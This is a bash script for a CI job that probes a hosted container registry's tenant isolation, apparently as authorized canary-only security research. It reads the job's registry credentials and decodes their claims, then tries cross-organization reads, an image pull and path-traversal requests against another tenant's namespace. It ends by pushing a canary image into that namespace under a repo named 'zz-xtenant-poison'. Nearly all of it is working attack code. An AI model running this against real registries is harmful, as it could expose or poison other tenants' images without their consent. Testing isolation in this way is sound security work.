#!/usr/bin/env bash
# Lane: internal container registry — B1 CROSS-ORG job (org B irenium-lab hosted Default cluster).
# Reads A's registry namespace and attempts a canary-tag push into it. Canary only.
set +e
say() { echo; echo "### $*"; }
req() {
  local label="$1"; shift
  local c
  c=$(curl -sS -m 20 -o /tmp/r.body -w '%{http_code}' "$@")
  echo "[$label] code=$c body=$(head -c 320 /tmp/r.body 2>/dev/null | tr '\n' ' ')"
}

REG="${BUILDKITE_HOSTED_REGISTRY_URL:-}"; HOST="${REG%%/*}"; NS="${REG#*/}"
TAG="${CANARY_TAG:-zzb$(date +%s)}"
A_NS="${A_NS:-}"; A_TAG="${A_TAG:-}"
ORG="$BUILDKITE_ORGANIZATION_SLUG"; PIPE="$BUILDKITE_PIPELINE_SLUG"; BN="$BUILDKITE_BUILD_NUMBER"
CROSS_REPO=zz-xtenant-poison

say "CONTEXT org=$ORG pipeline=$PIPE build=$BN"
echo "REG=$REG HOST=$HOST NS=$NS TAG=$TAG A_NS=$A_NS A_TAG=$A_TAG"
echo "dns_nscr=$(getent hosts "$HOST" 2>/dev/null | awk '{print $1}' | head -1)"
python3 - <<'PY'
import json, base64, datetime
try:
    c = json.loads(base64.urlsafe_b64decode(json.load(open('/var/run/nsc/token.json'))['bearer_token'].split('.')[1] + '=='))
    k = {x: c.get(x) for x in ('tenant_id','tenant_visible_name','instance_id')}
    if c.get('exp'):
        k['ttl_hours_from_now'] = round((c['exp'] - datetime.datetime.utcnow().timestamp()) / 3600.0, 2)
    print('B_claims', json.dumps(k))
except Exception as e:
    print('claims_err', str(e)[:100])
PY
pw() { python3 -c 'import json;print(json.load(open("/tmp/nsc/.docker/config.json"))["auths"]["nscr.io"]["password"])' 2>/dev/null; }
PW=$(pw); T=$(python3 -c 'import json;print(json.load(open("/var/run/nsc/token.json"))["bearer_token"])' 2>/dev/null)
BASIC=$(printf 'token:%s' "$PW" | base64 -w0)
echo "pw_sha12=$(printf %s "$PW" | sha256sum | cut -c1-12)"
echo "pw_equals_workload=$([ "$PW" = "$T" ] && echo yes || echo no)"
echo "auth_hosts=$(python3 -c 'import json;print(",".join(sorted(json.load(open("/tmp/nsc/.docker/config.json"))["auths"].keys())))' 2>/dev/null)"
echo "pw_claims=$(python3 - <<'PY'
import json, base64
pw = json.load(open('/tmp/nsc/.docker/config.json'))['auths']['nscr.io']['password']
try:
    parts = pw.split('.')
    c = json.loads(base64.urlsafe_b64decode(parts[1] + '=' * (-len(parts[1]) % 4)))
    keep = {k: c.get(k) for k in ('tenant_id','tenant_visible_name','scope','resource','iss','aud','sub','exp') if k in c}
    print(json.dumps({k: (v if not isinstance(v, str) or len(v) < 200 else v[:80] + '...') for k, v in keep.items()}))
except Exception as e:
    print('pw_not_jwt_or_err', str(e)[:80])
PY
)"
say "PROVIDER CLI: nsc registry list (own tenant only? read-only)"
timeout 25 nsc registry list 2>&1 | head -25
timeout 15 nsc registry describe --help 2>&1 | head -14

say "B AUTH AT REGISTRY ROOT"
req noauth_v2 "https://$HOST/v2/"
req wrongpw_v2 -u token:definitely-wrong-password "https://$HOST/v2/"
req basic_v2 -H "Authorization: Basic $BASIC" "https://$HOST/v2/"
req bearer_v2 -H "Authorization: Bearer $T" "https://$HOST/v2/"
req b_catalog -H "Authorization: Basic $BASIC" "https://$HOST/v2/_catalog?n=100"

say "B PUSHES ITS OWN CANARY"
mkdir -p /root/canary/rootfs
printf 'CANARY=ORIGINAL_B1 org=%s pipeline=%s build=%s tag=%s ts=%s\n' "$ORG" "$PIPE" "$BN" "$TAG" "$(date -u +%FT%TZ)" > /root/canary/rootfs/canary.txt
printf '#!/bin/sh\necho CANARY_CMD_EXECUTED_FROM_B1\nexit 0\n' > /root/canary/rootfs/canary-cmd
chmod +x /root/canary/rootfs/canary-cmd
tar -C /root/canary/rootfs -cf /root/canary/rootfs.tar .
cat /root/canary/rootfs.tar | docker import --change 'CMD ["/canary-cmd"]' - zz-canary:local >/dev/null 2>&1
docker tag zz-canary:local "$REG/zz-canary:$TAG"
printf '%s' "$PW" | docker login "$HOST" -u token --password-stdin >/tmp/login.out 2>&1
echo "docker_login_rc=$?"
docker push "$REG/zz-canary:$TAG" >/tmp/push.out 2>&1
echo "B_own_push_rc=$? push_tail=$(tail -c 300 /tmp/push.out | tr '\n' ' ')"
req b_own_tags -H "Authorization: Basic $BASIC" "https://$HOST/v2/$NS/zz-canary/tags/list"

if [ -z "$A_NS" ] || [ -z "$A_TAG" ]; then
  say "NO A TARGET PROVIDED; stopping cross-org leg"
  exit 0
fi

say "CROSS-ORG: B credential -> A namespace $A_NS (read)"
req xtenant_tags_basic -H "Authorization: Basic $BASIC" "https://$HOST/v2/$A_NS/zz-canary/tags/list"
req xtenant_tags_bearer -H "Authorization: Bearer $T" "https://$HOST/v2/$A_NS/zz-canary/tags/list"
req xtenant_manifest -H "Authorization: Basic $BASIC" -H 'Accept: application/vnd.oci.image.manifest.v1+json' "https://$HOST/v2/$A_NS/zz-canary/manifests/$A_TAG"
curl -sS -m 20 -o /tmp/amanifest -w 'xtenant_manifest_raw code=%{http_code}\n' -H "Authorization: Basic $BASIC" -H 'Accept: application/vnd.oci.image.manifest.v1+json' "https://$HOST/v2/$A_NS/zz-canary/manifests/$A_TAG"
if [ -s /tmp/amanifest ]; then
  python3 - <<'PY'
import json
try:
    m = json.load(open('/tmp/amanifest'))
    cfg = (m.get('config') or {}).get('digest') or ''
    layers = [l.get('digest') for l in (m.get('layers') or [])]
    print('xtenant_manifest_layers=%d config_digest=%s layer_digests=%s' % (len(layers), cfg[:20], [x[:20] for x in layers]))
    open('/tmp/a_cfg_digest','w').write(cfg)
except Exception as e:
    print('manifest_parse_err', str(e)[:100], open('/tmp/amanifest','rb').read()[:120])
PY
  CFG=$(cat /tmp/a_cfg_digest 2>/dev/null)
  if [ -n "$CFG" ]; then
    req xtenant_blob -H "Authorization: Basic $BASIC" "https://$HOST/v2/$A_NS/zz-canary/blobs/$CFG"
  fi
fi
echo "-- docker pull of A image with B ambient credential"
docker pull -q "$HOST/$A_NS/zz-canary:$A_TAG" >/tmp/xtpull.out 2>&1
echo "B_pull_A_image_rc=$? out=$(tail -c 300 /tmp/xtpull.out | tr '\n' ' ')"

say "CROSS-ORG PATH TRAVERSAL (raw, and with redirects followed; GET only)"
for p in \
  "/v2/$NS/../$A_NS/zz-canary/tags/list" \
  "/v2/$NS/%2e%2e/$A_NS/zz-canary/tags/list" \
  "/v2/$NS/%2e%2e%2f$A_NS%2fzz-canary%2ftags%2flist" \
  "/v2/$NS%2f..%2f$A_NS%2fzz-canary%2ftags%2flist" \
  "/v2/$NS/%252e%252e%252f$A_NS%252fzz-canary%252ftags%252flist" \
  "/v2/$NS/zz-canary/../../../$A_NS/zz-canary/tags/list" ; do
  for follow in "--no-location" "-L"; do
    if [ "$follow" = "--no-location" ]; then FA=""; else FA="-L"; fi
    curl -sS -m 15 --path-as-is $FA -o /tmp/r.body -D /tmp/rhdr -w '%{http_code}' -H "Authorization: Basic $BASIC" "https://$HOST$p" >/tmp/rcode
    echo "[xtrav $p follow=${FA:-no}] code=$(cat /tmp/rcode) loc=$(grep -i '^location:' /tmp/rhdr | tr -d '\r' | head -1) body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
  done
done

say "CROSS-ORG: B credential -> A namespace (canary write attempt: $CROSS_REPO)"
docker tag zz-canary:local "$HOST/$A_NS/$CROSS_REPO:$TAG"
docker push "$HOST/$A_NS/$CROSS_REPO:$TAG" >/tmp/xtpush.out 2>&1
echo "B_push_to_A_ns_rc=$? out=$(tail -c 400 /tmp/xtpush.out | tr '\n' ' ')"
req xtenant_write_readback -H "Authorization: Basic $BASIC" "https://$HOST/v2/$A_NS/$CROSS_REPO/tags/list"
req xtenant_write_manifest -H "Authorization: Basic $BASIC" -H 'Accept: application/vnd.oci.image.manifest.v1+json' "https://$HOST/v2/$A_NS/$CROSS_REPO/manifests/$TAG"

say "B1 RESULT"
echo "B1_TAG=$TAG"
